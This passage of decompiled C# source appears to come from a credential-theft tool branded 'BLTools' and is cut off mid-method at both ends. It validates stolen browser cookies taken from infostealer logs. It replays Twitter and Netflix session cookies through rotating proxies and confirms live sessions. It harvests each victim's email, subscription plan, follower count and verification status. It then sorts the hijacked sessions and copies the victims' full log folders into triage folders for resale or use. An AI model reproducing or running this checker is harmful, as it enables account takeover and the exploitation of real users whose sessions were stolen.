								string media = MainWindow.Pars(text3, "\"media_count\":", ",", 0);
								string verif = MainWindow.Pars(text3, "\"verified\":", ",", 0);
								if (this.soft)
								{
									if (!Alphaleonis.Win32.Filesystem.Directory.Exists(this.PathToFolder + "\\" + text4 + "\\Sorted by Year\\"))
									{
										Alphaleonis.Win32.Filesystem.Directory.CreateDirectory(this.PathToFolder + "\\" + text4 + "\\Sorted by Year\\");
									}
									if (text5.Contains("2006"))
									{
										if (!Alphaleonis.Win32.Filesystem.Directory.Exists(this.PathToFolder + "\\" + text4 + "\\Sorted by Year\\2006"))
										{
											Alphaleonis.Win32.Filesystem.Directory.CreateDirectory(this.PathToFolder + "\\" + text4 + "\\Sorted by Year\\2006");
										}
										Alphaleonis.Win32.Filesystem.File.AppendAllText(string.Concat(new string[]
										{
											this.PathToFolder,
											"\\",
											text4,
											"\\Sorted by Year\\2006\\[",
											followers,
											" sub] [",
											media,
											" media] [",
											verif,
											"] [",
											id,
											"].txt"
										}), string.Concat(new string[]
										{
											link,
											"\r\nProfile: https://twitter.com/",
											id,
											" | Followers: ",
											followers,
											" | Media: ",
											media,
											" | Verified Account: ",
											verif,
											" | Registered: ",
											text5,
											"\r\n---------------------------\r\n",
											text,
											"---------------------------\r\n\r\n"
										}));
									}
									if (text5.Contains("2007"))
									{
										if (!Alphaleonis.Win32.Filesystem.Directory.Exists(this.PathToFolder + "\\" + text4 + "\\Sorted by Year\\2007"))
										{
											Alphaleonis.Win32.Filesystem.Directory.CreateDirectory(this.PathToFolder + "\\" + text4 + "\\Sorted by Year\\2007");
										}
										Alphaleonis.Win32.Filesystem.File.AppendAllText(string.Concat(new string[]
										{
											this.PathToFolder,
											"\\",
											text4,
											"\\Sorted by Year\\2007\\[",
											followers,
											" sub] [",
											media,
											" media] [",
											verif,
											"] [",
											id,
											"].txt"
										}), string.Concat(new string[]
										{
											link,
											"\r\nProfile: https://twitter.com/",
											id,
											" | Followers: ",
											followers,
											" | Media: ",
											media,
											" | Verified Account: ",
											verif,
											" | Registered: ",
											text5,
											"\r\n---------------------------\r\n",
											text,
											"---------------------------\r\n\r\n"
										}));
									}
									if (text5.Contains("2008"))
									{
										if (!Alphaleonis.Win32.Filesystem.Directory.Exists(this.PathToFolder + "\\" + text4 + "\\Sorted by Year\\2008"))
										{
											Alphaleonis.Win32.Filesystem.Directory.CreateDirectory(this.PathToFolder + "\\" + text4 + "\\Sorted by Year\\2008");
										}
										Alphaleonis.Win32.Filesystem.File.AppendAllText(string.Concat(new string[]
										{
											this.PathToFolder,
											"\\",
											text4,
											"\\Sorted by Year\\2008\\[",
											followers,
											" sub] [",
											media,
											" media] [",
											verif,
											"] [",
											id,
											"].txt"
										}), string.Concat(new string[]
										{
											link,
											"\r\nProfile: https://twitter.com/",
											id,
											" | Followers: ",
											followers,
											" | Media: ",
											media,
											" | Verified Account: ",
											verif,
											" | Registered: ",
											text5,
											"\r\n---------------------------\r\n",
											text,
											"---------------------------\r\n\r\n"
										}));
									}
									if (text5.Contains("2009"))
									{
										if (!Alphaleonis.Win32.Filesystem.Directory.Exists(this.PathToFolder + "\\" + text4 + "\\Sorted by Year\\2009"))
										{
											Alphaleonis.Win32.Filesystem.Directory.CreateDirectory(this.PathToFolder + "\\" + text4 + "\\Sorted by Year\\2009");
										}
										Alphaleonis.Win32.Filesystem.File.AppendAllText(string.Concat(new string[]
										{
											this.PathToFolder,
											"\\",
											text4,
											"\\Sorted by Year\\2009\\[",
											followers,
											" sub] [",
											media,
											" media] [",
											verif,
											"] [",
											id,
											"].txt"
										}), string.Concat(new string[]
										{
											link,
											"\r\nProfile: https://twitter.com/",
											id,
											" | Followers: ",
											followers,
											" | Media: ",
											media,
											" | Verified Account: ",
											verif,
											" | Registered: ",
											text5,
											"\r\n---------------------------\r\n",
											text,
											"---------------------------\r\n\r\n"
										}));
									}
									if (text5.Contains("2010"))
									{
										if (!Alphaleonis.Win32.Filesystem.Directory.Exists(this.PathToFolder + "\\" + text4 + "\\Sorted by Year\\2010"))
										{
											Alphaleonis.Win32.Filesystem.Directory.CreateDirectory(this.PathToFolder + "\\" + text4 + "\\Sorted by Year\\2010");
										}
										Alphaleonis.Win32.Filesystem.File.AppendAllText(string.Concat(new string[]
										{
											this.PathToFolder,
											"\\",
											text4,
											"\\Sorted by Year\\2010\\[",
											followers,
											" sub] [",
											media,
											" media] [",
											verif,
											"] [",
											id,
											"].txt"
										}), string.Concat(new string[]
										{
											link,
											"\r\nProfile: https://twitter.com/",
											id,
											" | Followers: ",
											followers,
											" | Media: ",
											media,
											" | Verified Account: ",
											verif,
											" | Registered: ",
											text5,
											"\r\n---------------------------\r\n",
											text,
											"---------------------------\r\n\r\n"
										}));
									}
									if (text5.Contains("2011"))
									{
										if (!Alphaleonis.Win32.Filesystem.Directory.Exists(this.PathToFolder + "\\" + text4 + "\\Sorted by Year\\2011"))
										{
											Alphaleonis.Win32.Filesystem.Directory.CreateDirectory(this.PathToFolder + "\\" + text4 + "\\Sorted by Year\\2011");
										}
										Alphaleonis.Win32.Filesystem.File.AppendAllText(string.Concat(new string[]
										{
											this.PathToFolder,
											"\\",
											text4,
											"\\Sorted by Year\\2011\\[",
											followers,
											" sub] [",
											media,
											" media] [",
											verif,
											"] [",
											id,
											"].txt"
										}), string.Concat(new string[]
										{
											link,
											"\r\nProfile: https://twitter.com/",
											id,
											" | Followers: ",
											followers,
											" | Media: ",
											media,
											" | Verified Account: ",
											verif,
											" | Registered: ",
											text5,
											"\r\n---------------------------\r\n",
											text,
											"---------------------------\r\n\r\n"
										}));
									}
									if (text5.Contains("2012"))
									{
										if (!Alphaleonis.Win32.Filesystem.Directory.Exists(this.PathToFolder + "\\" + text4 + "\\Sorted by Year\\2012"))
										{
											Alphaleonis.Win32.Filesystem.Directory.CreateDirectory(this.PathToFolder + "\\" + text4 + "\\Sorted by Year\\2012");
										}
										Alphaleonis.Win32.Filesystem.File.AppendAllText(string.Concat(new string[]
										{
											this.PathToFolder,
											"\\",
											text4,
											"\\Sorted by Year\\2012\\[",
											followers,
											" sub] [",
											media,
											" media] [",
											verif,
											"] [",
											id,
											"].txt"
										}), string.Concat(new string[]
										{
											link,
											"\r\nProfile: https://twitter.com/",
											id,
											" | Followers: ",
											followers,
											" | Media: ",
											media,
											" | Verified Account: ",
											verif,
											" | Registered: ",
											text5,
											"\r\n---------------------------\r\n",
											text,
											"---------------------------\r\n\r\n"
										}));
									}
									if (text5.Contains("2013"))
									{
										if (!Alphaleonis.Win32.Filesystem.Directory.Exists(this.PathToFolder + "\\" + text4 + "\\Sorted by Year\\2013"))
										{
											Alphaleonis.Win32.Filesystem.Directory.CreateDirectory(this.PathToFolder + "\\" + text4 + "\\Sorted by Year\\2013");
										}
										Alphaleonis.Win32.Filesystem.File.AppendAllText(string.Concat(new string[]
										{
											this.PathToFolder,
											"\\",
											text4,
											"\\Sorted by Year\\2013\\[",
											followers,
											" sub] [",
											media,
											" media] [",
											verif,
											"] [",
											id,
											"].txt"
										}), string.Concat(new string[]
										{
											link,
											"\r\nProfile: https://twitter.com/",
											id,
											" | Followers: ",
											followers,
											" | Media: ",
											media,
											" | Verified Account: ",
											verif,
											" | Registered: ",
											text5,
											"\r\n---------------------------\r\n",
											text,
											"---------------------------\r\n\r\n"
										}));
									}
									if (text5.Contains("2014"))
									{
										if (!Alphaleonis.Win32.Filesystem.Directory.Exists(this.PathToFolder + "\\" + text4 + "\\Sorted by Year\\2014"))
										{
											Alphaleonis.Win32.Filesystem.Directory.CreateDirectory(this.PathToFolder + "\\" + text4 + "\\Sorted by Year\\2014");
										}
										Alphaleonis.Win32.Filesystem.File.AppendAllText(string.Concat(new string[]
										{
											this.PathToFolder,
											"\\",
											text4,
											"\\Sorted by Year\\2014\\[",
											followers,
											" sub] [",
											media,
											" media] [",
											verif,
											"] [",
											id,
											"].txt"
										}), string.Concat(new string[]
										{
											link,
											"\r\nProfile: https://twitter.com/",
											id,
											" | Followers: ",
											followers,
											" | Media: ",
											media,
											" | Verified Account: ",
											verif,
											" | Registered: ",
											text5,
											"\r\n---------------------------\r\n",
											text,
											"---------------------------\r\n\r\n"
										}));
									}
									if (text5.Contains("2015"))
									{
										if (!Alphaleonis.Win32.Filesystem.Directory.Exists(this.PathToFolder + "\\" + text4 + "\\Sorted by Year\\2015"))
										{
											Alphaleonis.Win32.Filesystem.Directory.CreateDirectory(this.PathToFolder + "\\" + text4 + "\\Sorted by Year\\2015");
										}
										Alphaleonis.Win32.Filesystem.File.AppendAllText(string.Concat(new string[]
										{
											this.PathToFolder,
											"\\",
											text4,
											"\\Sorted by Year\\2015\\[",
											followers,
											" sub] [",
											media,
											" media] [",
											verif,
											"] [",
											id,
											"].txt"
										}), string.Concat(new string[]
										{
											link,
											"\r\nProfile: https://twitter.com/",
											id,
											" | Followers: ",
											followers,
											" | Media: ",
											media,
											" | Verified Account: ",
											verif,
											" | Registered: ",
											text5,
											"\r\n---------------------------\r\n",
											text,
											"---------------------------\r\n\r\n"
										}));
									}
									if (text5.Contains("2016"))
									{
										if (!Alphaleonis.Win32.Filesystem.Directory.Exists(this.PathToFolder + "\\" + text4 + "\\Sorted by Year\\2016"))
										{
											Alphaleonis.Win32.Filesystem.Directory.CreateDirectory(this.PathToFolder + "\\" + text4 + "\\Sorted by Year\\2016");
										}
										Alphaleonis.Win32.Filesystem.File.AppendAllText(string.Concat(new string[]
										{
											this.PathToFolder,
											"\\",
											text4,
											"\\Sorted by Year\\2016\\[",
											followers,
											" sub] [",
											media,
											" media] [",
											verif,
											"] [",
											id,
											"].txt"
										}), string.Concat(new string[]
										{
											link,
											"\r\nProfile: https://twitter.com/",
											id,
											" | Followers: ",
											followers,
											" | Media: ",
											media,
											" | Verified Account: ",
											verif,
											" | Registered: ",
											text5,
											"\r\n---------------------------\r\n",
											text,
											"---------------------------\r\n\r\n"
										}));
									}
									if (text5.Contains("2017"))
									{
										if (!Alphaleonis.Win32.Filesystem.Directory.Exists(this.PathToFolder + "\\" + text4 + "\\Sorted by Year\\2017"))
										{
											Alphaleonis.Win32.Filesystem.Directory.CreateDirectory(this.PathToFolder + "\\" + text4 + "\\Sorted by Year\\2017");
										}
										Alphaleonis.Win32.Filesystem.File.AppendAllText(string.Concat(new string[]
										{
											this.PathToFolder,
											"\\",
											text4,
											"\\Sorted by Year\\2017\\[",
											followers,
											" sub] [",
											media,
											" media] [",
											verif,
											"] [",
											id,
											"].txt"
										}), string.Concat(new string[]
										{
											link,
											"\r\nProfile: https://twitter.com/",
											id,
											" | Followers: ",
											followers,
											" | Media: ",
											media,
											" | Verified Account: ",
											verif,
											" | Registered: ",
											text5,
											"\r\n---------------------------\r\n",
											text,
											"---------------------------\r\n\r\n"
										}));
									}
									if (text5.Contains("2018"))
									{
										if (!Alphaleonis.Win32.Filesystem.Directory.Exists(this.PathToFolder + "\\" + text4 + "\\Sorted by Year\\2018"))
										{
											Alphaleonis.Win32.Filesystem.Directory.CreateDirectory(this.PathToFolder + "\\" + text4 + "\\Sorted by Year\\2018");
										}
										Alphaleonis.Win32.Filesystem.File.AppendAllText(string.Concat(new string[]
										{
											this.PathToFolder,
											"\\",
											text4,
											"\\Sorted by Year\\2018\\[",
											followers,
											" sub] [",
											media,
											" media] [",
											verif,
											"] [",
											id,
											"].txt"
										}), string.Concat(new string[]
										{
											link,
											"\r\nProfile: https://twitter.com/",
											id,
											" | Followers: ",
											followers,
											" | Media: ",
											media,
											" | Verified Account: ",
											verif,
											" | Registered: ",
											text5,
											"\r\n---------------------------\r\n",
											text,
											"---------------------------\r\n\r\n"
										}));
									}
									if (text5.Contains("2019"))
									{
										if (!Alphaleonis.Win32.Filesystem.Directory.Exists(this.PathToFolder + "\\" + text4 + "\\Sorted by Year\\2019"))
										{
											Alphaleonis.Win32.Filesystem.Directory.CreateDirectory(this.PathToFolder + "\\" + text4 + "\\Sorted by Year\\2019");
										}
										Alphaleonis.Win32.Filesystem.File.AppendAllText(string.Concat(new string[]
										{
											this.PathToFolder,
											"\\",
											text4,
											"\\Sorted by Year\\2019\\[",
											followers,
											" sub] [",
											media,
											" media] [",
											verif,
											"] [",
											id,
											"].txt"
										}), string.Concat(new string[]
										{
											link,
											"\r\nProfile: https://twitter.com/",
											id,
											" | Followers: ",
											followers,
											" | Media: ",
											media,
											" | Verified Account: ",
											verif,
											" | Registered: ",
											text5,
											"\r\n---------------------------\r\n",
											text,
											"---------------------------\r\n\r\n"
										}));
									}
									if (text5.Contains("2020"))
									{
										if (!Alphaleonis.Win32.Filesystem.Directory.Exists(this.PathToFolder + "\\" + text4 + "\\Sorted by Year\\2020"))
										{
											Alphaleonis.Win32.Filesystem.Directory.CreateDirectory(this.PathToFolder + "\\" + text4 + "\\Sorted by Year\\2020");
										}
										Alphaleonis.Win32.Filesystem.File.AppendAllText(string.Concat(new string[]
										{
											this.PathToFolder,
											"\\",
											text4,
											"\\Sorted by Year\\2020\\[",
											followers,
											" sub] [",
											media,
											" media] [",
											verif,
											"] [",
											id,
											"].txt"
										}), string.Concat(new string[]
										{
											link,
											"\r\nProfile: https://twitter.com/",
											id,
											" | Followers: ",
											followers,
											" | Media: ",
											media,
											" | Verified Account: ",
											verif,
											" | Registered: ",
											text5,
											"\r\n---------------------------\r\n",
											text,
											"---------------------------\r\n\r\n"
										}));
									}
									if (text5.Contains("2021"))
									{
										if (!Alphaleonis.Win32.Filesystem.Directory.Exists(this.PathToFolder + "\\" + text4 + "\\Sorted by Year\\2021"))
										{
											Alphaleonis.Win32.Filesystem.Directory.CreateDirectory(this.PathToFolder + "\\" + text4 + "\\Sorted by Year\\2021");
										}
										Alphaleonis.Win32.Filesystem.File.AppendAllText(string.Concat(new string[]
										{
											this.PathToFolder,
											"\\",
											text4,
											"\\Sorted by Year\\2021\\[",
											followers,
											" sub] [",
											media,
											" media] [",
											verif,
											"] [",
											id,
											"].txt"
										}), string.Concat(new string[]
										{
											link,
											"\r\nProfile: https://twitter.com/",
											id,
											" | Followers: ",
											followers,
											" | Media: ",
											media,
											" | Verified Account: ",
											verif,
											" | Registered: ",
											text5,
											"\r\n---------------------------\r\n",
											text,
											"---------------------------\r\n\r\n"
										}));
									}
									if (text5.Contains("2022"))
									{
										if (!Alphaleonis.Win32.Filesystem.Directory.Exists(this.PathToFolder + "\\" + text4 + "\\Sorted by Year\\2022"))
										{
											Alphaleonis.Win32.Filesystem.Directory.CreateDirectory(this.PathToFolder + "\\" + text4 + "\\Sorted by Year\\2022");
										}
										Alphaleonis.Win32.Filesystem.File.AppendAllText(string.Concat(new string[]
										{
											this.PathToFolder,
											"\\",
											text4,
											"\\Sorted by Year\\2022\\[",
											followers,
											" sub] [",
											media,
											" media] [",
											verif,
											"] [",
											id,
											"].txt"
										}), string.Concat(new string[]
										{
											link,
											"\r\nProfile: https://twitter.com/",
											id,
											" | Followers: ",
											followers,
											" | Media: ",
											media,
											" | Verified Account: ",
											verif,
											" | Registered: ",
											text5,
											"\r\n---------------------------\r\n",
											text,
											"---------------------------\r\n\r\n"
										}));
									}
									if (MainWindow.twitter_sfl && Convert.ToInt32(followers) >= Convert.ToInt32(MainWindow.twittersubs))
									{
										this.DirectoryCopy(foldercopy.Replace(foldername, "\\" + folder), string.Concat(new string[]
										{
											this.PathToFolder,
											"\\",
											text4,
											"\\[BLTools] Full Logs\\[",
											followers,
											" sub] [",
											media,
											" media] ",
											folder
										}));
										string text6 = string.Concat(new string[]
										{
											this.PathToFolder,
											"\\",
											text4,
											"\\[BLTools] Full Logs\\[",
											followers,
											" sub] [",
											media,
											" media] ",
											folder,
											"\\[BLTools] CheCkeR"
										});
										if (!Alphaleonis.Win32.Filesystem.Directory.Exists(text6))
										{
											Alphaleonis.Win32.Filesystem.Directory.CreateDirectory(text6);
										}
										Alphaleonis.Win32.Filesystem.File.AppendAllText(string.Concat(new string[]
										{
											text6,
											"\\[",
											followers,
											" sub] [",
											media,
											" media] [",
											verif,
											"] [",
											id,
											"].txt"
										}), string.Concat(new string[]
										{
											link,
											"\r\nProfile: https://twitter.com/",
											id,
											" | Followers: ",
											followers,
											" | Media: ",
											media,
											" | Verified Account: ",
											verif,
											" | Registered: ",
											text5,
											"\r\n---------------------------\r\n",
											text,
											"---------------------------\r\n\r\n"
										}));
										Alphaleonis.Win32.Filesystem.File.AppendAllText(text6 + "\\cookies_" + id + ".txt", text);
									}
									string text7 = this.resfold + "\\Twitter Cookies";
									if (!Alphaleonis.Win32.Filesystem.Directory.Exists(this.PathToFolder + "\\" + text7))
									{
										Alphaleonis.Win32.Filesystem.Directory.CreateDirectory(this.PathToFolder + "\\" + text7);
									}
									Alphaleonis.Win32.Filesystem.File.WriteAllText(string.Concat(new string[]
									{
										this.PathToFolder,
										"\\",
										text7,
										"\\[",
										followers,
										" sub] [",
										media,
										" media] [",
										verif,
										"] [",
										id,
										"].txt"
									}), text);
									if (followers == "0")
									{
										Alphaleonis.Win32.Filesystem.File.AppendAllText(this.PathToFolder + "\\" + text4 + "\\NoFollowers.txt", string.Concat(new string[]
										{
											link,
											"\r\nProfile: https://twitter.com/",
											id,
											" | Followers: ",
											followers,
											" | Media: ",
											media,
											" | Verified Account: ",
											verif,
											" | Registered: ",
											text5,
											"\r\n---------------------------\r\n",
											text,
											"---------------------------\r\n\r\n"
										}));
									}
									else
									{
										base.Dispatcher.BeginInvoke(new MethodInvoker(delegate()
										{
											System.Windows.Controls.TextBox textBox = this.textBox11;
											textBox.Text = string.Concat(new string[]
											{
												textBox.Text,
												"[Twitter] : Followers: ",
												followers,
												" | Media: ",
												media,
												" | Verified: ",
												verif,
												" | https://twitter.com/",
												id,
												"\r\n"
											});
										}), Array.Empty<object>());
										Alphaleonis.Win32.Filesystem.File.AppendAllText(this.PathToFolder + "\\" + text4 + "\\Followers.txt", string.Concat(new string[]
										{
											link,
											"\r\nProfile: https://twitter.com/",
											id,
											" | Followers: ",
											followers,
											" | Media: ",
											media,
											" | Verified Account: ",
											verif,
											" | Registered: ",
											text5,
											"\r\n---------------------------\r\n",
											text,
											"---------------------------\r\n\r\n"
										}));
										if (!Alphaleonis.Win32.Filesystem.Directory.Exists(this.PathToFolder + "\\" + text4 + "\\Followers\\"))
										{
											Alphaleonis.Win32.Filesystem.Directory.CreateDirectory(this.PathToFolder + "\\" + text4 + "\\Followers\\");
										}
										Alphaleonis.Win32.Filesystem.File.AppendAllText(string.Concat(new string[]
										{
											this.PathToFolder,
											"\\",
											text4,
											"\\Followers\\[",
											followers,
											" sub] [",
											media,
											" media] [",
											verif,
											"] [",
											id,
											"].txt"
										}), string.Concat(new string[]
										{
											link,
											"\r\nProfile: https://twitter.com/",
											id,
											" | Followers: ",
											followers,
											" | Media: ",
											media,
											" | Verified Account: ",
											verif,
											" | Registered: ",
											text5,
											"\r\n---------------------------\r\n",
											text,
											"---------------------------\r\n\r\n"
										}));
									}
									if (verif == "true")
									{
										Alphaleonis.Win32.Filesystem.File.AppendAllText(this.PathToFolder + "\\" + text4 + "\\Verified.txt", string.Concat(new string[]
										{
											link,
											"\r\nProfile: https://twitter.com/",
											id,
											" | Followers: ",
											followers,
											" | Media: ",
											media,
											" | Verified Account: ",
											verif,
											" | Registered: ",
											text5,
											"\r\n---------------------------\r\n",
											text,
											"---------------------------\r\n\r\n"
										}));
									}
									if (media != "0")
									{
										Alphaleonis.Win32.Filesystem.File.AppendAllText(this.PathToFolder + "\\" + text4 + "\\Media.txt", string.Concat(new string[]
										{
											link,
											"\r\nProfile: https://twitter.com/",
											id,
											" | Followers: ",
											followers,
											" | Media: ",
											media,
											" | Verified Account: ",
											verif,
											" | Registered: ",
											text5,
											"\r\n---------------------------\r\n",
											text,
											"---------------------------\r\n\r\n"
										}));
									}
								}
							}
							else
							{
								Alphaleonis.Win32.Filesystem.File.AppendAllText(this.PathToFolder + "\\" + text4 + "\\Good_errorCheckInfo.txt", string.Concat(new string[]
								{
									link,
									"\r\nProfile: https://twitter.com/",
									id,
									"\r\n---------------------------\r\n",
									text,
									"---------------------------\r\n\r\n"
								}));
							}
							this.cookiesCounter++;
							this.valideCounter++;
							this.twitterCounter++;
							result = "true";
							break;
						}
						this.cookiesCounter++;
						result = "false";
						break;
					}
				}
				catch (HttpException ex)
				{
					if (ex.Status.ToString().Contains("Status code: 401") || ex.Status.ToString().Contains("Status code: 413") || ex.Status.ToString().Contains("Status code: 403"))
					{
						this.cookiesCounter++;
						result = "false";
						break;
					}
					this.errorCounter++;
					if (num == this.errcount)
					{
						this.cookiesCounter++;
						result = "false";
						break;
					}
					num++;
					if (proxy != "")
					{
						proxy = this.proxyList[MainWindow.Random.Next(0, this.proxyList.Count)];
					}
				}
			}
			return result;
		}

		// Token: 0x06000026 RID: 38 RVA: 0x000192D0 File Offset: 0x000174D0
		private string NetflixChecker(string link, string proxy, string folder, string filename, string foldercopy, string foldername)
		{
			int num = 0;
			string result;
			for (;;)
			{
				try
				{
					using (HttpRequest httpRequest = new HttpRequest())
					{
						switch (MainWindow.GT)
						{
						case MainWindow.GetType.HTTP:
						{
							string[] array = proxy.Split(new char[]
							{
								':'
							});
							HttpProxyClient httpProxyClient = HttpProxyClient.Parse(array[0] + ":" + array[1]);
							if (this.upproxy)
							{
								httpProxyClient.Username = array[2];
								httpProxyClient.Password = array[3];
							}
							httpRequest.Proxy = httpProxyClient;
							break;
						}
						case MainWindow.GetType.SOCKS4:
						{
							string[] array2 = proxy.Split(new char[]
							{
								':'
							});
							Socks4ProxyClient socks4ProxyClient = Socks4ProxyClient.Parse(array2[0] + ":" + array2[1]);
							if (this.upproxy)
							{
								socks4ProxyClient.Username = array2[2];
								socks4ProxyClient.Password = array2[3];
							}
							httpRequest.Proxy = socks4ProxyClient;
							break;
						}
						case MainWindow.GetType.SOCKS5:
						{
							string[] array3 = proxy.Split(new char[]
							{
								':'
							});
							Socks5ProxyClient socks5ProxyClient = Socks5ProxyClient.Parse(array3[0] + ":" + array3[1]);
							if (this.upproxy)
							{
								socks5ProxyClient.Username = array3[2];
								socks5ProxyClient.Password = array3[3];
							}
							httpRequest.Proxy = socks5ProxyClient;
							break;
						}
						}
						httpRequest.ConnectTimeout = this.timeoutcnt;
						string[] source = Alphaleonis.Win32.Filesystem.File.ReadAllLines(link);
						if (this.ck)
						{
							source = (from x in source
							select x + "\t").ToArray<string>();
						}
						if (this.soft)
						{
							httpRequest.Cookies = new CookieDictionary(false);
							httpRequest.SslProtocols = SslProtocols.Tls12;
							httpRequest.KeepAlive = true;
							httpRequest.IgnoreProtocolErrors = true;
							httpRequest.UserAgent = "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/97.0.4692.71 Safari/537.36";
						}
						string text = string.Empty;
						if (this.soft)
						{
							foreach (string text2 in source.Distinct<string>())
							{
								try
								{
									if (text2.Contains("\t") && text2.Contains(".") && text2.Contains("/") && text2.Split(new char[]
									{
										'\t'
									})[0].Contains("netflix.com") && !httpRequest.Cookies.ContainsKey(text2.Split(new char[]
									{
										'\t'
									})[5]))
									{
										httpRequest.Cookies.Add(text2.Split(new char[]
										{
											'\t'
										})[5], text2.Split(new char[]
										{
											'\t'
										})[6]);
										if (MainWindow.netflix_t)
										{
											double num2 = this.ConvertToUnixTimestamp(this.timestp);
											text = string.Concat(new string[]
											{
												text,
												text2.Split(new char[]
												{
													'\t'
												})[0],
												"\t",
												text2.Split(new char[]
												{
													'\t'
												})[1],
												"\t",
												text2.Split(new char[]
												{
													'\t'
												})[2],
												"\t",
												text2.Split(new char[]
												{
													'\t'
												})[3],
												"\t",
												num2.ToString(),
												"\t",
												text2.Split(new char[]
												{
													'\t'
												})[5],
												"\t",
												text2.Split(new char[]
												{
													'\t'
												})[6],
												"\r\n"
											});
										}
										else
										{
											text = string.Concat(new string[]
											{
												text,
												text2.Split(new char[]
												{
													'\t'
												})[0],
												"\t",
												text2.Split(new char[]
												{
													'\t'
												})[1],
												"\t",
												text2.Split(new char[]
												{
													'\t'
												})[2],
												"\t",
												text2.Split(new char[]
												{
													'\t'
												})[3],
												"\t",
												text2.Split(new char[]
												{
													'\t'
												})[4],
												"\t",
												text2.Split(new char[]
												{
													'\t'
												})[5],
												"\t",
												text2.Split(new char[]
												{
													'\t'
												})[6],
												"\r\n"
											});
										}
									}
								}
								catch (Exception)
								{
								}
							}
						}
						if (!httpRequest.Cookies.ToString().Contains("NetflixId"))
						{
							result = "false";
							break;
						}
						httpRequest.AddHeader("Accept", "text/html,application/xhtml+xml,application/xml;q=0.9,image/avif,image/webp,*/*;q=0.8");
						string text3 = httpRequest.Get("https://www.netflix.com/YourAccount", null).ToString();
						if (text3.Contains("\"ownerToken\":\""))
						{
							string text4 = this.resfold + "\\Netflix";
							if (!Alphaleonis.Win32.Filesystem.Directory.Exists(this.PathToFolder + "\\" + text4))
							{
								Alphaleonis.Win32.Filesystem.Directory.CreateDirectory(this.PathToFolder + "\\" + text4);
							}
							if (!text3.Contains("data-uia=\"no-streaming-plan-label\">") && !text3.Contains("data-uia=\"plan-label\"><b>"))
							{
								string str = MainWindow.Pars(text3, "\"ownerToken\":\"", "\"", 0);
								text3 = httpRequest.Get("https://www.netflix.com/SwitchProfile?tkn=" + str, null).ToString();
								text3 = httpRequest.Get("https://www.netflix.com/YourAccount", null).ToString();
							}
							string email = MainWindow.Pars(Regex.Unescape(text3 ?? ""), "class=\"account-section-item account-section-email\">", "<", 0);
							if (email.Trim() == "")
							{
								email = "Not Found";
							}
							string premium = string.Empty;
							if (text3.Contains("data-uia=\"no-streaming-plan-label\">"))
							{
								premium = "No Streaming Plan";
							}
							else
							{
								premium = MainWindow.Pars(Regex.Unescape(text3 ?? ""), "data-uia=\"plan-label\"><b>", "<", 0);
							}
							if (this.soft)
							{
								string text5 = "Dasar,Asas,Basis,Basic,Básico,Essentiel,Osnovni,Base,Alap,Podstawowy,Básico,Minim,Perus,Cơ bản,Temel,Αρχικό,Базовый,Базовий,בסיסית,أساسية,बेसिक,พื้นฐาน,基本,ベーシック,베이식,基本";
								string text6 = "Standar,Standart,Estándar,Standardni,Standard,Standaard,Padrão,Tupla,Tiêu chuẩn,Τυπικό,Стандартный,Стандартний,סטנדרטית,قياسية,स्टैंडर्ड,มาตรฐาน,标准,スタンダード,스탠다드,標準";
								string text7 = "Premium,Prémium,Perhe,Cao cấp,Özel,Πλήρες,Премиум,Преміум,פרמיום,مميزة,प्रीमियम,พรีเมียม,高级,プレミアム,프리미엄,高級";
								string text8 = this.resfold + "\\Netflix Cookies";
								if (text7.Contains(premium) || text6.Contains(premium) || text5.Contains(premium))
								{
									string text9 = string.Concat(new string[]
									{
										this.PathToFolder,
										"\\",
										text4,
										"\\[BLTools] Full Logs\\",
										folder,
										"\\[BLTools] CheCkeR"
									});
									if (MainWindow.netflix_sfl)
									{
										this.DirectoryCopy(foldercopy.Replace(foldername, "\\" + folder), string.Concat(new string[]
										{
											this.PathToFolder,
											"\\",
											text4,
											"\\[BLTools] Full Logs\\",
											folder
										}));
										text9 = string.Concat(new string[]
										{
											this.PathToFolder,
											"\\",
											text4,
											"\\[BLTools] Full Logs\\",
											folder,
											"\\[BLTools] CheCkeR"
										});
										if (!Alphaleonis.Win32.Filesystem.Directory.Exists(text9))
										{
											Alphaleonis.Win32.Filesystem.Directory.CreateDirectory(text9);
										}
									}
									if (!Alphaleonis.Win32.Filesystem.Directory.Exists(this.PathToFolder + "\\" + text8))
									{
										Alphaleonis.Win32.Filesystem.Directory.CreateDirectory(this.PathToFolder + "\\" + text8);
									}
									if (text7.Contains(premium))
									{
										base.Dispatcher.BeginInvoke(new MethodInvoker(delegate()
										{
											System.Windows.Controls.TextBox textBox = this.textBox11;
											textBox.Text = string.Concat(new string[]
											{
												textBox.Text,
												"[Netflix Premium] : Plan: ",
												premium,
												" | Email: ",
												email,
												"\r\n"
											});
										}), Array.Empty<object>());
										Alphaleonis.Win32.Filesystem.File.AppendAllText(this.PathToFolder + "\\" + text4 + "\\Premium.txt", string.Concat(new string[]
										{
											link,
											"\r\nEmail: ",
											email,
											" | Plan: ",
											premium,
											"\r\n---------------------------\r\n",
											text,
											"---------------------------\r\n\r\n"
										}));
										if (MainWindow.netflix_sfl)
										{
											Alphaleonis.Win32.Filesystem.File.AppendAllText(text9 + "\\Premium.txt", string.Concat(new string[]
											{
												link,
												"\r\nEmail: ",
												email,
												" | Plan: ",
												premium,
												"\r\n---------------------------\r\n",
												text,
												"---------------------------\r\n\r\n"
											}));
											Alphaleonis.Win32.Filesystem.File.AppendAllText(text9 + "\\cookies.txt", text);
										}
										Alphaleonis.Win32.Filesystem.File.WriteAllText(string.Concat(new string[]
										{
											this.PathToFolder,
											"\\",
											text8,
											"\\[Premium - ",
											premium,
											"] [",
											email,
											"].txt"
										}), text);
									}
									if (text5.Contains(premium))
									{
										Alphaleonis.Win32.Filesystem.File.AppendAllText(this.PathToFolder + "\\" + text4 + "\\Basic.txt", string.Concat(new string[]
										{
											link,
											"\r\nEmail: ",
											email,
											" | Plan: ",
											premium,
											"\r\n---------------------------\r\n",
											text,
											"---------------------------\r\n\r\n"
										}));
										if (MainWindow.netflix_sfl)
										{
											Alphaleonis.Win32.Filesystem.File.AppendAllText(text9 + "\\Basic.txt", string.Concat(new string[]
											{
												link,
												"\r\nEmail: ",
												email,
												" | Plan: ",
												premium,
												"\r\n---------------------------\r\n",
												text,
												"---------------------------\r\n\r\n"
											}));
											Alphaleonis.Win32.Filesystem.File.AppendAllText(text9 + "\\cookies.txt", text);
										}
										Alphaleonis.Win32.Filesystem.File.WriteAllText(string.Concat(new string[]
										{
											this.PathToFolder,
											"\\",
											text8,
											"\\[Basic - ",
											premium,
											"] [",
											email,
											"].txt"
										}), text);
									}
									if (text6.Contains(premium))
